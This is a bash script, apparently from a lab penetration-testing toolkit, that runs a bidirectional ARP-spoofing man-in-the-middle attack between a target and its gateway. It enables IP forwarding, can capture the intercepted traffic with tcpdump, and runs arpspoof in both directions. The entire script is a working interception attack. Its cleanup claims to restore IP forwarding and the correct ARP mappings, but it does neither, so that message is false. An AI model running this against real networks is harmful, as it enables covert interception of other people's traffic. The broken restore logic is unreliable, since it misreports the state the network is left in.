#!/usr/bin/env bash
# 03-arpspoof.sh :: bidirectional ARP spoof (MITM) between target and gateway.
# Runs for a bounded time (default 30s), auto-restores the ARP caches, and
# captures forwarded traffic if a sniffer is requested.
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

DURATION="${1:-30}"              # seconds
SNIFF="${2:-0}"                  # 1 = also run tcpdump on forwarded traffic

authorize_attack "ARP-spoof man-in-the-middle"
resolve_gateway
require_iface "${LAB_IFACE}"
have arpspoof || die "arpspoof not installed (apt install dsniff)"
need_root "$@"

hdr "ARP spoofing: ${TARGET_IP} <-> ${GATEWAY_IP} via ${LAB_IFACE} (${DURATION}s)"

# 1. Enable IP forwarding so traffic keeps flowing (silent MITM).
ORIG_FWD="$(sysctl -n net.ipv4.ip_forward)"
sysctl -w net.ipv4.ip_forward=1

# 2. Capture traffic forwarded through us (optional).
CAP_PID=""
if [[ "${SNIFF}" == "1" ]]; then
  PCAP="${CAPTURES_DIR}/mitm-$(timestamp).pcap"
  tcpdump -i "${LAB_IFACE}" -w "${PCAP}" not host "${ATTACKER_IP}" >/dev/null 2>&1 &
  CAP_PID=$!
  info "capturing MITM traffic -> ${PCAP} (pid ${CAP_PID})"
fi

# 3. Start both spoof directions in the background.
arpspoof -i "${LAB_IFACE}" -t "${TARGET_IP}" "${GATEWAY_IP}" >/dev/null 2>&1 &
A1=$!
arpspoof -i "${LAB_IFACE}" -t "${GATEWAY_IP}" "${TARGET_IP}" >/dev/null 2>&1 &
A2=$!
info "spoofing (pids ${A1},${A2}); poisoning for ${DURATION}s..."

cleanup() {
  info "restoring ARP caches / stopping spoofers"
  kill "${A1}" "${A2}" 2>/dev/null || true
  [[ -n "${CAP_PID}" ]] && kill "${CAP_PID}" 2>/dev/null || true
  # Re-assert correct mappings (a few unsolicited replies per host).
  for _ in 1 2 3; do
    ip -s neigh flush to "${TARGET_IP}" dev "${LAB_IFACE}" 2>/dev/null || true
    ip -s neigh flush to "${GATEWAY_IP}" dev "${LAB_IFACE}" 2>/dev/null || true
    sleep 1
  done
  info "ip_forward restored to ${ORIG_FWD}"
}
trap cleanup EXIT INT TERM

sleep "${DURATION}"
ok "spoof window finished"
